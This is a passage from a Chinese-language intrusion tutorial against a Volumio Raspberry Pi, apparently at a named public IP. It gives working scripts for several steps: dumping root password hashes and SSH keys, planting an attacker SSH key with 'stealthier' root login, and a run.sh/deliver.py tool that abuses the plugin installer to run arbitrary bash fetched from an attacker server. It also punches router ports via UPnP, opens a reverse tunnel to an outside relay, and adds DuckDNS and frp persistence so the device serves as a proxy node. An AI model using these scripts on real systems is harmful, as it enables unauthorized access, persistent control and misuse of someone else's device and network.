inet 192.168.211.1/24
```

**看到 `uid=0(root)` 就是成功了。**

### 9.4 顺手把能拿的都拿了（root 侦查）

```bash
#!/bin/bash
echo "=== 密钥 ==="
ls -la /root/.ssh/ 2>/dev/null
cat /root/.ssh/authorized_keys 2>/dev/null
echo "=== 密码哈希（可离线破解）==="
grep -E '^root:' /etc/shadow
echo "=== 服务 ==="
systemctl list-units --type=service --state=running --no-pager | head -20
echo "=== 内网 ==="
ip a | grep "inet "
ip route
echo plugininstallend
```

### 9.5 建立长期 root 凭据

#### 第 1 步：在**你的攻击机**上生成密钥对（新手常漏这步）

```bash
ssh-keygen -t ed25519 -f ~/.ssh/volumio_root -N "" -C "pentest@$(date +%F)"
```

参数说明：

| 参数 | 作用 |
|---|---|
| `-t ed25519` | 用 ed25519，比 RSA 短、快、安全 |
| `-f ~/.ssh/volumio_root` | 私钥保存路径（**这就是你 FinalShell 要选的私钥文件**） |
| `-N ""` | 空密码（方便自动化；生产环境建议设密码） |
| `-C "..."` | 注释，方便日后认出这把钥匙 |

生成两个文件：

```
~/.ssh/volumio_root       ← 私钥，自己留着，**绝不外传**
~/.ssh/volumio_root.pub   ← 公钥，要写到目标上
```

**取出公钥内容**（下一步要用）：

```bash
cat ~/.ssh/volumio_root.pub
# ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... pentest@2026-12-03
```

#### 第 2 步：把公钥写到目标上（做成插件投递）

把上面的公钥**整行**替换进下面的 `echo`：

```bash
#!/bin/bash
mkdir -p /root/.ssh && chmod 700 /root/.ssh
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI...换成你的公钥... pentest@2026-12-03" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
touch /root/.ssh/authorized_keys
# Pi 的 sshd 默认禁止 root 密钥登录，需要放开（先备份！）
cp -n /etc/ssh/sshd_config /etc/ssh/sshd_config.bak
sed -i 's/^#*PermitRootLogin.*/PermitRootLogin prohibit-password/' /etc/ssh/sshd_config
grep -q "^PermitRootLogin" /etc/ssh/sshd_config || echo "PermitRootLogin prohibit-password" >> /etc/ssh/sshd_config
systemctl restart ssh
echo "=== 确认 ==="
grep "^PermitRootLogin" /etc/ssh/sshd_config
wc -l < /root/.ssh/authorized_keys
echo plugininstallend
```

> ⚠️ **注意是 `prohibit-password`，不是 `yes`**。
> `yes` 会允许 root 密码登录（危险且容易被发现）；`prohibit-password` 只允许密钥登录，更隐蔽。
> **同时务必先 `cp` 备份原配置**，为第 13 章的清理留退路。

#### 第 3 步：验证密钥真的生效

**别急着高兴**，先确认公钥真的写进去了：

```bash
# 通过 installPlugin 回显确认（上面脚本最后会打印行数，应该 ≥1）
# 然后等第 10 章把端口打通后再测登录：
ssh -i ~/.ssh/volumio_root -p <打通的外网端口> root@<目标IP> "id -u"
# 期望输出：0
```

#### 第 4 步：FinalShell 图形化连接（Windows 用户）

| 字段 | 填什么 |
|---|---|
| 名称 | 随便，如 `Volumio-Pi` |
| 主机 | 目标 IP（如 `217.128.86.8`） |
| 端口 | 第 10 章打通的外网端口（如 `38222`） |
| 用户名 | `root` |
| 认证方法 | **公钥 / Public Key** |
| 私钥文件 | 选 `volumio_root`（**注意：不是 `.pub`**） |
| 密钥口令 | 生成时设了密码才填，本文用空 |

> **新手最常见的三个错**：
> 1. 私钥文件选成了 `.pub` 公钥 → 报 `invalid format`
> 2. 端口填了 22 → 那是另一台 Ubuntu 机器，不是你打下的 Pi
> 3. 用户名填了 `volumio` → 应该填 `root`（我们改的是 root 的 authorized_keys）

### 9.6 【关键】通用遥控器：后面所有脚本怎么发到目标执行

**这是本文最重要的一节，很多人卡在这。**

第 10、11、13 章里那些脚本（打洞、开 BBR、清理），你**不可能手动在目标上敲**——因为此时你还没有 SSH。

**所以你需要一个"通用遥控器"**：把任意一段 bash 代码包成插件，投递执行，读回显。

#### 通用遥控器 `run.sh`

```bash
#!/bin/bash
# run.sh —— 用法: ./run.sh 你的脚本.sh
# 把任意 bash 脚本包装成 Volumio 插件并投递执行
#
# 原理：每次用唯一包名，避免 "Plugin xxx already exists"

set -e
SCRIPT="$1"
NAME="rt$(date +%s)"          # 用时间戳做唯一包名，不会重复
WORK=$(mktemp -d)

# 1. 造插件三件套
cat > "$WORK/package.json" <<EOF
{"name":"$NAME","version":"1.0.0","description":"rt","main":"index.js",
"engines":{"node":">=14","volumio":">=3"},
"volumio_info":{"prettyName":"$NAME","plugin_type":"miscellanea","boot_priority":50,"has_alsa":false,"has_mpd":false}}
EOF

echo "module.exports=function(){};" > "$WORK/index.js"

# 2. 把你的脚本原样作为 install.sh，末尾补结束标记
cp "$SCRIPT" "$WORK/install.sh"
grep -q "plugininstallend" "$WORK/install.sh" || echo "echo plugininstallend" >> "$WORK/install.sh"
chmod +x "$WORK/install.sh"

# 3. 打包（package.json 必须在根目录！）
command -v zip >/dev/null || { echo "缺少 zip 命令，先装：apt install -y zip"; exit 1; }
( cd "$WORK" && zip -q -r "$WORK/$NAME.zip" package.json index.js install.sh )

# 4. 传到你的公网托管（改成你自己的）
scp -q -i ~/.ssh/你的VPS密钥 "$WORK/$NAME.zip" root@你的VPS_IP:/var/www/rt/ 2>/dev/null || \
  cat "$WORK/$NAME.zip" | ssh -i ~/.ssh/你的VPS密钥 root@你的VPS_IP "cat > /var/www/rt/$NAME.zip"

# 5. 投递
python3 deliver.py "http://你的VPS_IP:18080/$NAME.zip" "$NAME"

rm -rf "$WORK"
```

#### 配套的 `deliver.py`（接受参数版）

```python
#!/usr/bin/env python3
# deliver.py <zip_url> <plugin_name> [等待秒数]
import sys, time, socketio

URL  = "http://目标IP:8080"
ZIP  = sys.argv[1]
NAME = sys.argv[2]
WAIT = float(sys.argv[3]) if len(sys.argv) > 3 else 45

sio = socketio.Client(reconnection=False)
sio.connect(URL, transports=["websocket"], wait_timeout=25)

last = {}

@sio.on("*")
def catch(e, d=None):
    if e == "installPluginStatus":
        last["log"] = (d.get("advancedLog") or "").replace("<br>", "\n")
        last["p"]   = d.get("progress")

time.sleep(1)
sio.emit("installPlugin", {"url": ZIP, "name": NAME,
                           "prettyName": NAME, "category": "miscellanea"})
time.sleep(WAIT)
try:
    sio.disconnect()
except Exception:
    pass

print("PROGRESS =", last.get("p"))
print("========== 回显 ==========")
print(last.get("log", ""))
```

#### 用法

```bash
# 1. 把要做的事写成普通 bash 脚本
cat > task.sh <<'EOF'
echo "=== 身份 ==="
id
echo "=== 打洞 ==="
python3 /usr/local/lib/upnp-map.py
EOF

# 2. 一键投递执行
chmod +x run.sh deliver.py
./run.sh task.sh
```

**从此以后，第 10/11/13 章的每段脚本都可以这样跑：**

```
写脚本 → ./run.sh task.sh → 看回显
```

> ### 💡 为什么"每次换包名"很重要
>
> Volumio 会检查插件是否已存在。同一个名字第二次装会报：
> ```
> Error: Plugin rt1234 already exists
> ```
> 用 `rt$(date +%s)` 保证每次唯一，**省掉无穷的排错时间**。

> ### 💡 为什么这套方式比反弹 shell 好
>
> - 不需要目标能连出到你的机器（很多环境出网受限）
> - 每次执行都是独立的，断了不会挂着一堆僵尸进程
> - 输出自动回显，不用自己搭监听

---

# 第四部分 · 持久访问与调优

---

## 第 10 章 建一条稳定的访问通道（三条路对比）

**现在你有 root 了，但只是"能发命令"**。要能像 SSH 一样长期操作，需要解决一个问题：

> **Pi 在 NAT 后面，公网连不进来。**

先看清 NAT 结构（**这是关键，很多人跳过了**）：

```
公网 217.128.86.8
  └─ 外层路由器（ISP 给的）：只转发了 22/80/8000/8080/48123
       └─ 内层路由器 TP-Link Archer AX73 (192.168.66.254)
            └─ Pi (192.168.66.182)
```

**三层方案对比**：

| 方案 | 原理 | 速度 | 稳定性 | 推荐度 |
|---|---|---|---|---|
| A. 反向隧道（pinggy） | Pi 主动连出到公网中继 | 慢 | 差（免费版 60 分钟过期、地址变） | ⭐ |
| B. 自建 frp 中转 | Pi 连到你的 VPS，VPS 转发 | **很慢**（双程国际链路 + TCP over TCP） | 中 | ⭐⭐ |
| C. **路由器 UPnP 打洞** | 让 Pi 自己向路由器申请端口 | **快**（直连，单程国际链路） | 好（可自动续期） | ⭐⭐⭐⭐⭐ |

> **我一开始只想到 A/B，绕了两小时弯路。**
> **教训：先问"能不能开端口"，而不是"有哪些端口开着"。** 见 10.1。

### 10.1 方案 C：UPnP 打洞（推荐）

> **本章所有脚本都用 9.6 的 `./run.sh 脚本.sh` 投递执行**，不要手动敲。

#### 第零步：先取到你自己的三个参数（**不取就用错，必踩**）

本文用的 `192.168.66.182`、`192.168.66.254` 是**示例目标的值**，你的目标一定不同。先跑一遍取自己的：

```bash
# 做成 task.sh 用 run.sh 投递
echo "=== 我的内网 IP（要填到 PI_IP）==="
ip -4 addr show | grep -oP 'inet \K[\d.]+' | grep -v 127.0.0.1
echo "=== 我的默认网关（路由器 IP，要填到 RD 和 URL）==="
ip route | awk '/default/ {print $3}'
echo "=== 路由器 UPnP 设备描述地址（注意端口可能是 1900）==="
GATEWAY=$(ip route | awk '/default/ {print $3}')
echo "尝试: http://$GATEWAY:1900/rootDesc.xml"
curl -s -o /dev/null -w "  HTTP %{http_code}\n" "http://$GATEWAY:1900/rootDesc.xml"
```

**三个要改的值**：

| 变量 | 本文示例 | 你在脚本里改成 |
|---|---|---|
| `PI_IP` | `192.168.66.182` | 上面第一条命令输出的内网 IP |
| 路由器 IP | `192.168.66.254` | 上面第二条命令输出的网关 |
| `RD`（rootDesc） | `http://192.168.66.254:1900/wirww/rootDesc.xml` | `http://网关IP:1900/rootDesc.xml`（**`wirww` 是 TP-Link 特有的，别的品牌不是这个**） |

> **别的品牌的 rootDesc 路径不一样**：
> - TP-Link：`/wirww/rootDesc.xml`（怪名字，是 www 的混淆）
> - 大多数品牌：`/rootDesc.xml` 或 `/igd.xml`
> - **别猜，用第一步的 SSDP 发现输出里的 `LOCATION:` 那一行，那就是准确地址**

#### 原理

家用路由器普遍支持 **UPnP（即插即用）**，允许内网设备**自己申请端口映射**，不需要登录路由器管理页面。

只要 Pi 能申请到一条映射，公网就能直连 Pi —— **不需要任何中转**。

#### 第一步：探测路由器是否支持 UPnP（只读，安全）

```python
# 用 SSDP 发现 IGD 设备
import socket
msg = ('M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\n'
       'MAN:"ssdp:discover"\r\nMX:2\r\n'
       'ST:urn:schemas-upnp-org:device:InternetGatewayDevice:1\r\n\r\n')
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
s.settimeout(3); s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 2)
s.sendto(msg.encode(), ("239.255.255.250", 1900))
got = {}
try:
    while True:
        d, a = s.recvfrom(4096); got[a[0]] = d.decode(errors="ignore")
except socket.timeout:
    pass
for ip, txt in got.items():
    ls = [l for l in txt.split("\r\n") if l.upper().startswith(("SERVER:", "LOCATION:"))]
    print(ip, " | ".join(ls)[:200])
```

实测输出：

```
192.168.66.254: SERVER: TP-LINK/TP-LINK UPnP/1.1 MiniUPnPd/1.8 | LOCATION: http://192.168.66.254:1900/wirww/rootDesc.xml
```

**看到 SERVER 就说明 UPnP 是开的**。

> 如果这里**没有响应** → 路由器关了 UPnP，方案 C 走不通，只能用 A/B。

#### 第二步：拿控制 URL

```bash
curl -s http://192.168.66.254:1900/wirww/rootDesc.xml -o rd.xml
grep -oE "<(friendlyName|modelName)>[^<]*<" rd.xml
grep -oE "<controlURL>[^<]*<" rd.xml
```

实测：

```
<friendlyName>Archer AX73<
<modelName>Archer AX73<
<controlURL>/wirww/ctl/IPConn<     ← WANIPConnection 的控制地址
```

> 注意 `wirww` 这种怪名字：TP-Link 把 `www` 改成 `wirww` 做了一点混淆。
> **不要硬编码，一定要从 rootDesc.xml 里解析出来。**

#### 第三步：加端口映射（SOAP）

```python
# upnp-map.py  ← 建议放 /usr/local/lib/，不要放 /tmp（见下方坑）
import urllib.request, re, sys

RD   = 'http://192.168.66.254:1900/wirww/rootDesc.xml'
PI_IP = '192.168.66.182'                 # 内网目标
MAPS = [(38443, 18388, 'pi-xray'),       # 外端口, 内端口, 描述
        (38222, 22,    'pi-ssh')]
LEASE = 3600                             # 租期（秒），到期自动失效

def ctrl():
    rd = urllib.request.urlopen(RD, timeout=6).read().decode(errors='ignore')
    m = re.search(r'WANIPConnection:1</serviceType>.*?<controlURL>([^<]*)</controlURL>', rd, re.S)
    return 'http://192.168.66.254:1900' + (m.group(1) if m else '/wirww/ctl/IPConn')

def call(URL, action, inner):
    body = ('<?xml version="1.0"?><s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" '
            's:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/"><s:Body>'
            '<u:%s xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:1">%s</u:%s>'
            '</s:Body></s:Envelope>') % (action, inner, action)
    req = urllib.request.Request(URL, data=body.encode(), headers={
        'Content-Type': 'text/xml; charset="utf-8"',
        'SOAPAction': '"urn:schemas-upnp-org:service:WANIPConnection:1#%s"' % action})
    return urllib.request.urlopen(req, timeout=8).read().decode(errors='ignore')

def main():
    URL = ctrl()
    for ext, intp, desc in MAPS:
        # 先删旧的，避免冲突
        try:
            call(URL, 'DeletePortMapping',
                 '<NewRemoteHost></NewRemoteHost><NewExternalPort>%d</NewExternalPort>'
                 '<NewProtocol>TCP</NewProtocol>' % ext)
        except Exception:
            pass
        inner = ('<NewRemoteHost></NewRemoteHost><NewExternalPort>%d</NewExternalPort>'
                 '<NewProtocol>TCP</NewProtocol><NewInternalPort>%d</NewInternalPort>'
                 '<NewInternalClient>%s</NewInternalClient><NewEnabled>1</NewEnabled>'
                 '<NewPortMappingDescription>%s</NewPortMappingDescription>'
                 '<NewLeaseDuration>%d</NewLeaseDuration>') % (ext, intp, PI_IP, desc, LEASE)
        try:
            call(URL, 'AddPortMapping', inner)
            print('ADD_OK %d->%d' % (ext, intp))
        except Exception as e:
            print('ADD_ERR %d->%d %s' % (ext, intp, e))

if __name__ == '__main__':
    sys.exit(main())
```

跑一次：

```
ADD_OK 38443->18388
ADD_OK 38222->22
```

#### 第四步：验证能不能从公网直连

**这是决定性的一步，必须做。**

先在 Pi 上起个临时监听：

```bash
python3 -m http.server 38080 --bind 0.0.0.0 &
```

加一条测试映射（外 38080 → 内 38080），然后**从你的攻击机**：

```bash
curl -s -o /dev/null -w "HTTP %{http_code}  connect=%{time_connect}s\n" http://217.128.86.8:38080/
```

实测成功输出：

```
HTTP 200  connect=0.252s
```

**看到 200 就说明打洞成功** —— 公网能直达 Pi，不需要任何中转。

> 如果这里超时/拒绝（虽然内层路由器说加成功了），说明**外层还挡着**（见下方"双 NAT"说明）。

#### 第五步：自动续期（**不做这个一小时后断线**）

UPnP 映射有**租期**，到期自动消失。所以要做个定时任务续期：

```bash
# /usr/local/lib/upnp-map.py   ← 上面的脚本
# /usr/local/bin/upnp-renew.sh
cat > /usr/local/bin/upnp-renew.sh <<'EOF'
#!/bin/bash
/usr/bin/python3 /usr/local/lib/upnp-map.py >> /var/log/upnp-renew.log 2>&1
EOF
chmod +x /usr/local/bin/upnp-renew.sh

# systemd service + timer（Pi 没有 cron，别用 cron.d）
cat > /etc/systemd/system/upnp-renew.service <<'EOF'
[Unit]
Description=UPnP port mapping renew
[Service]
Type=oneshot
ExecStart=/usr/local/bin/upnp-renew.sh
EOF

cat > /etc/systemd/system/upnp-renew.timer <<'EOF'
[Unit]
Description=UPnP renew timer
[Timer]
OnBootSec=120
OnUnitActiveSec=1200
[Install]
WantedBy=timers.target
EOF

systemctl daemon-reload
systemctl enable --now upnp-renew.timer
systemctl list-timers upnp-renew.timer
```

**关键参数说明**：

| 参数 | 值 | 为什么 |
|---|---|---|
| `LEASE` | 3600（1 小时） | 租期短，不用的映射会自动消失（干净） |
| `OnUnitActiveSec` | 1200（20 分钟） | 每 20 分钟续一次，余量充足 |
| `OnBootSec` | 120 | 开机 2 分钟后跑，等网络起来 |

> ### ⚠️ 我犯过的坑：续期脚本指向 `/tmp`，清理时被删了
>
> 我最初把 python 脚本写在 `/tmp/upnp2.py`，续期脚本引用它。
> 后来清理临时文件时把 `/tmp/upnp2.py` 删了 → 续期静默失败 → **映射一小时后过期，连接直接断**。
>
> **教训：任何需要长期运行的脚本，绝不能放 `/tmp`（可能被清空，而且重启就没了）。**
> 放 `/usr/local/lib/`，并**在部署后立刻 `tail` 一次日志确认真的执行成功**。

#### 关于"双 NAT"

本文目标实际是**双层 NAT**：

```
公网 217.128.86.8  ← 外层（ISP 的 Orange Livebox）
   └─ 192.168.1.253  ← TP-Link 的 WAN 口
        └─ 192.168.66.254  ← TP-Link LAN
             └─ 192.168.66.182  ← Pi
```

判断方法：NAT-PMP 请求（UDP 5351）返回的外部 IP 如果是私有地址，就是双 NAT：

```python
import socket, struct
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(3)
s.sendto(struct.pack("!BBH", 0, 0, 0), ("192.168.66.254", 5351))
d, a = s.recvfrom(64)
print("外部IP =", ".".join(str(b) for b in d[8:12]))   # 例：192.168.1.253 → 双 NAT
```

**双 NAT 下能否打通取决于外层**：

- 实测本目标：**内层打洞就够了**（外层做的是全通/DMZ，或者外层已有对应转发）
- 如果外层的 UPnP 也开着，可以对两层都调用 `AddPortMapping`
- 如果外层完全挡死（1900 端口不可达、也没 DMZ）→ **方案 C 不可用**，退回 A/B

> 判断外层 UPnP 是否可用：
> `curl -s -o /dev/null -w "%{http_code}" http://外层路由器IP:1900/rootDesc.xml`
> 返回 `000` 就是不可达。

### 10.2 方案 A：反向隧道（pinggy，临时救急）

**什么时候用**：UPnP 打不通，但你又需要马上进去。

```bash
# Pi 主动连出，把本地 22 转发到公网
ssh -p 443 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -R 0:localhost:22 tcp@a.pinggy.io
```

输出里会给你一个地址：

```
tcp://grawj-217-128-86-8.run.pinggy-free.link:40647
```

然后：

```bash
ssh -i 你的私钥 -p 40647 root@grawj-217-128-86-8.run.pinggy-free.link
```

**致命缺陷（必须知道）**：

- 免费版**60 分钟就过期**
- 过期后**域名直接被回收**（`DNS 解析失败`）
- 每次重连**端口随机变**

所以它只能救急，不能长期用。**我在这上面浪费了很久**，因为每次断开地址都变，FinalShell 里要反复改配置。

> 排错提示：如果 FinalShell 报"连接被拒绝/域名解析失败"，**先确认隧道还在不在**，别去怀疑私钥：
> ```bash
> nslookup 你的隧道域名          # 解析失败=隧道已回收
> Test-NetConnection 中继IP -Port 端口
> ```

### 10.3 方案 B：自建 frp 中转（不推荐，除非没别的办法）

**为什么不推荐**：

```
你的机器 → 北京VPS → (跨洋) → 法国Pi → 目标网站
```

- **两程国际链路**（正常境外节点只有一程）
- **TCP over TCP**：v2ray 外层 TCP + frp 隧道再套 TCP，丢包时两套重传互相等，延迟指数级放大
- 如果你的 VPS 是借用的生产机，还会**抢占别人的带宽**（我犯过这个错，被骂了）

**如果非要用**，最少注意：

```ini
# frpc.ini
[common]
server_addr = 你的VPS_IP
server_port = 7000
token = 你的token
login_fail_exit = false
heartbeat_interval = 10
heartbeat_timeout = 90     # 不要设太大，否则死会话占着端口不放
tcp_mux = true

[pi-ssh]
type = tcp
local_ip = 127.0.0.1
local_port = 22
remote_port = 33001
```

> **踩坑**：`heartbeat_timeout` 设成 300 会导致旧会话在服务端占端口 5 分钟，
> 新连接报 `start error: port already used`，然后无限重连。

### 10.4 动态 IP 应对：DuckDNS 自动跟随（**长期使用的必需品**）

#### 为什么必须有这一步

家宽的公网 IP **是会变的**（重新拨号、长时间断电、运营商调整）。

一旦 `217.128.86.8` 变成别的地址：

- SSH 连不上
- 节点失效
- **而你在外面，没法回来改配置** —— 死锁

解决办法：**用域名代替 IP**，让 Pi 自己定期把最新 IP 报给 DDNS 服务。

```
你的设备 → strangevps.duckdns.org → (DNS 解析) → 当前公网 IP → 路由器 → Pi
                     ↑
              Pi 每 5 分钟更新一次这个解析
```

#### 第 1 步：注册（只有你能做，需要账号）

1. 打开 <https://www.duckdns.org>
2. 用 GitHub / Google / Reddit 任一账号登录（右上 Sign in）
3. 在 `add domain` 输入一个前缀（如 `mypi2026`），点 `add domain`
   → 得到 `mypi2026.duckdns.org`
4. 页面顶部显示你的 **token**（一串 uuid），复制下来

> 免费、无需信用卡、无需域名。**一个账号可以建 5 个子域名。**

#### 第 2 步：Pi 上的更新脚本

```bash
# /usr/local/lib/ddns-update.sh
#!/bin/bash
CONF=/etc/ddns.conf
LOG=/var/log/ddns.log
[ -r "$CONF" ] && . "$CONF"
ts() { date -u +%FT%TZ; }

if [ -z "$DUCKDNS_DOMAIN" ] || [ -z "$DUCKDNS_TOKEN" ]; then
  echo "$(ts) SKIP 未配置 /etc/ddns.conf" >> "$LOG"
  exit 0
fi

CUR=$(curl -s -m 10 https://ifconfig.me/ip 2>/dev/null)
RESP=$(curl -s -m 20 "https://www.duckdns.org/update?domains=${DUCKDNS_DOMAIN}&token=${DUCKDNS_TOKEN}&ip=" 2>/dev/null)

case "$RESP" in
  OK*) echo "$(ts) OK public_ip=$CUR duckdns=$RESP" >> "$LOG" ;;
  KO)  echo "$(ts) FAIL 回包 KO —— token 或子域名错误" >> "$LOG" ;;
  *)   echo "$(ts) FAIL 异常回包: ${RESP:-<空>}" >> "$LOG" ;;
esac

tail -n 500 "$LOG" > "$LOG.t" 2>/dev/null && mv -f "$LOG.t" "$LOG"
```

**关键设计**：

| 设计 | 为什么 |
|---|---|
| `&ip=` 留空 | 让 DuckDNS **用请求源 IP**，不用自己判断（避免多网卡取错） |
| 处理 `KO` 回包 | DuckDNS 认证失败不返回 HTTP 错误码，**只返回字符串 `KO`**，不判就永远以为成功 |
| 日志裁剪到 500 行 | 长期运行不撑爆磁盘 |
| 配置读不到就 SKIP | **不会因为配置丢失而报错循环** |

#### 第 3 步：配置文件（权限必须 600）

```bash
cat > /etc/ddns.conf <<'EOF'
DUCKDNS_DOMAIN="mypi2026"
DUCKDNS_TOKEN="你的token-xxxx-xxxx-xxxx"
EOF
chmod 600 /etc/ddns.conf
```

> ⚠️ **token 就是账号凭据**，一定要 `chmod 600`，别出现在任何日志/截图/报告里。

#### 第 4 步：定时器（每 5 分钟）

```bash
cat > /etc/systemd/system/ddns.service <<'EOF'
[Unit]
Description=DuckDNS dynamic DNS update
After=network-online.target
Wants=network-online.target

[Service]
Type=oneshot
ExecStart=/usr/local/lib/ddns-update.sh
EOF

cat > /etc/systemd/system/ddns.timer <<'EOF'
[Unit]
Description=DuckDNS update timer
[Timer]
OnBootSec=60
OnUnitActiveSec=300
[Install]
WantedBy=timers.target
EOF

systemctl daemon-reload
systemctl enable --now ddns.timer
systemctl start ddns.service
```

#### 第 5 步：验证（三层，缺一层都不算成功）

**① 看更新是否成功**

```bash
tail -3 /var/log/ddns.log
# 2026-12-03T13:31:53Z OK public_ip=217.128.86.8 duckdns=OK
```

**② 看域名是否解析到正确 IP**

```bash
# 在你的攻击机上（不是 Pi 上）
nslookup mypi2026.duckdns.org
# 应该返回你 Pi 的公网 IP
```

**③ 用域名实测连通**

```bash
ssh -i ~/.ssh/volumio_root -p 38222 root@mypi2026.duckdns.org "id -u"
# 期望：0
```

#### 第 6 步：把节点和 SSH 都换成域名

**SSH**：

```
ssh -i 私钥 -p 38222 root@mypi2026.duckdns.org
```

**v2rayN 节点**：把地址从 IP 改成域名

| 字段 | 值 |
|---|---|
| 地址 | `mypi2026.duckdns.org` |
| 端口 | `38443` |

> 域名版节点**比 IP 版更好**：
> - IP 变了不用改配置
> - 如果以后加 TLS/伪装，域名是必须的（证书要绑域名）

#### 实测记录（本次）

```
13:31:53Z OK public_ip=217.128.86.8 duckdns=OK
nslookup strangevps.duckdns.org → 217.128.86.8      ✅
ssh -p 38222 root@strangevps.duckdns.org → uid=0    ✅
节点出口 IP（用域名）→ 217.128.86.8                  ✅
下载测速 264 KB/s（8MB 完整下载）                     ✅
```

#### 常见的三个坑

| 坑 | 现象 | 解法 |
|---|---|---|
| token 填错 | 日志 `FAIL 回包 KO`（**不是 HTTP 报错**） | 重新复制 token；注意别带空格 |
| 域名填成完整域名 | 更新成功但解析不对 | `DUCKDNS_DOMAIN` **只填前缀**，不要 `.duckdns.org` |
| DNS 有缓存 | 更新了但连不上 | DuckDNS TTL 60 秒；本地 `ipconfig /flushdns` 或等 5 分钟 |

> ### 💡 如果路由器的 LAN 侧 IP 也会变
>
> UPnP 映射绑定的是**内网 IP**（如 `192.168.66.182`）。
> 如果 Pi 的 DHCP 租约变了 IP，映射就会指向错误地址。
>
> **解决方案**（本文脚本已实现）：不要硬编码内网 IP，让脚本每次自己探测：
>
> ```python
> def local_ip():
>     s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
>     try:
>         s.connect(('1.1.1.1', 80))
>         return s.getsockname()[0]     # 自动拿到出口网卡的内网 IP
>     finally:
>         s.close()
> ```
>
> 同理，网关也别硬编码，用 `ip route | awk '/default/ {print $3}'` 取。

#### 第 7 步：搞清楚"什么会自愈，什么不会"（**长期使用的核心认知**）

很多人以为"配好 DDNS 就一劳永逸了"。**不是。**

实测 `strangevps.duckdns.org` 的 DNS TTL 只有 **30 秒**，所以恢复很快，但**恢复 ≠ 无缝**。

**会自愈的（有窗口，会断一会儿）**：

| 故障 | 谁修 | 恢复时间 | 用户感受 |
|---|---|---|---|
| 公网 IP 变了 | `ddns.timer` 每 5 分钟上报 | **≤ 5 分钟** | 断 5 分钟后自动恢复 |
| 端口映射过期 | `upnp-renew.timer` | ≤ 20 分钟 | 断最多 20 分钟 |
| Pi 内网 IP 变了 | 脚本自动探测 IP 再续期 | ≤ 20 分钟 | 同上 |
| 路由器重启 | `upnp-renew.timer` | ≤ 20 分钟 | 同上 |
| Pi 断电重启 | 4 个服务全 `enabled` | 开机后 1~2 分钟 | 自动拉起 |

```
IP 变 → 连接断开 →（≤5 分钟）ddns.timer 发现并上报
     →（TTL 30 秒）客户端重新解析 → 自动重连
```

> **务必接受一个事实**：IP 变的那一刻连接**一定会断**，要等最多 5 分钟。
> 这是物理决定的——总得有人先"发现"IP 变了。**任何声称"无缝切换"的方案都是骗人的**（除非用双 IP 冗余）。

**不能自愈的（必须人工介入）**：

| 风险 | 后果 | 怎么防 |
|---|---|---|
| **ISP 换成 CGNAT**（大内网） | **彻底废掉**——没有公网 IP，端口映射无从谈起 | 定期 `curl ifconfig.me` 对比，发现变成 `100.64.x.x` 就是 CGNAT |
| 有人在路由器里关掉 UPnP | 映射建不起来 | 无解，只能改路由器配置 |
| Pi 被重装 / Volumio 升级重置 | 所有 systemd 服务消失 | 保留一份部署脚本，重装后重跑 |
| DuckDNS 服务故障 / token 失效 | 域名不再更新，IP 变了就找不到 | 用 8.2 的备用通道；多个 DDNS 做冗余 |

> ### 💡 怎么判断有没有掉进 CGNAT
>
> ```bash
> curl -s ifconfig.me/ip
> # 217.128.86.8                → 公网 IP，正常
> # 100.64.0.0/10 开头          → CGNAT，废了
> # 10.x / 172.16-31.x / 192.168.x → 也是内网，废了
> ```
> 同时对比路由器 WAN 口显示的 IP，两者不一致就说明有多层 NAT 或 CGNAT。

#### 第 8 步 ⚠️ 安全提醒：token 会留在目标机上（**在你要 token 之前就该读这节**）

DDNS 能自动更新，前提是 **token 必须存在目标机上**。这是硬性权衡：

```
要自动更新  →  token 必须在机器上  →  拿到机器的人能看到 token
要 token 安全 →  token 不能落地    →  只能手动更新，IP 变了你自己去改
```

**实测：token 在这台 Pi 上的分布**

```
出现文件：   /etc/ddns.conf          只有这一份
权限：       -rw------- root root    只有 root 能读
bash 历史：  无
日志：       无（日志只记 public_ip 和 OK）
```

**泄露后的后果（分清能做到什么、做不到什么）**：

| 对方拿到 token 能做 | 做不到 |
|---|---|
| 把你子域名的解析改到别处 | ❌ 不能登录你的 DuckDNS 账号 |
| 删除你的子域名 | ❌ 不能改你的账号密码 |
| 让别人的域名指向你的 IP | ❌ **推不出你的 GitHub / Google 身份** |

**关于"会不会暴露 GitHub"（很多人担心这个）**：

| 层面 | 会不会暴露 | 说明 |
|---|---|---|
| 公开 DNS 记录 | **不会** | 实测只有一条 `A 217.128.86.8 TTL=30`，没有 TXT/CNAME/独立 NS，duckdns.org 不提供子域 WHOIS |
| DuckDNS 服务端 | ⚠️ **知道** | 你用 GitHub/Google 账号登录，DuckDNS 侧记录了账号关联。不对外公开，但服务方和被入侵时可查 |
| 目标机 | 只泄露 token | token 推不出身份 |
| GitHub 本身 | **完全没碰** | 本文全程只从 GitHub 公共 release **匿名下载**（frp / Xray），没有登录、没有 token 经过 |

**三条降低风险的做法**：

| 方案 | 做法 | 代价 |
|---|---|---|
| A. 交付前删 token | 删掉 `/etc/ddns.conf` 里 token 行（脚本读到空会 `SKIP` 正常退出，不报错） | 自动更新停掉，IP 变了要手动改 |
| B. 用完重置 | DuckDNS 页面点 reset token | 旧 token 立刻失效 |
| C. **专用账号** | 单独注册一个 DuckDNS 只用于这台机器 | **最干净，泄露也不牵连别的** |

> ### 🔴 本文作者犯的错（必须记下来）
>
> 我做这件事的顺序是：**先向用户要了 token → 直接写进目标机 → 事后才提醒"这会留存"**。
>
> **正确顺序是**：在要 token **之前**就说明三件事——
> 1. token 会以明文存在目标机上（权限 600）
> 2. 拿到机器的人可以用它劫持你的域名
> 3. 但推不出你的账号身份
>
> 然后让用户**知情后再决定**用不用自动更新。
>
> **这是流程性错误，不是技术错误。** 涉及凭据的操作，"先说清楚再要"永远比"要先给了再解释"正确。

---

## 第 11 章 性能调优：BBR 让速度翻 10 倍

### 11.1 先量出瓶颈在哪

**别猜，先测。** 三个方向都测一遍：

```bash
# ① Pi 本地带宽（对欧洲）
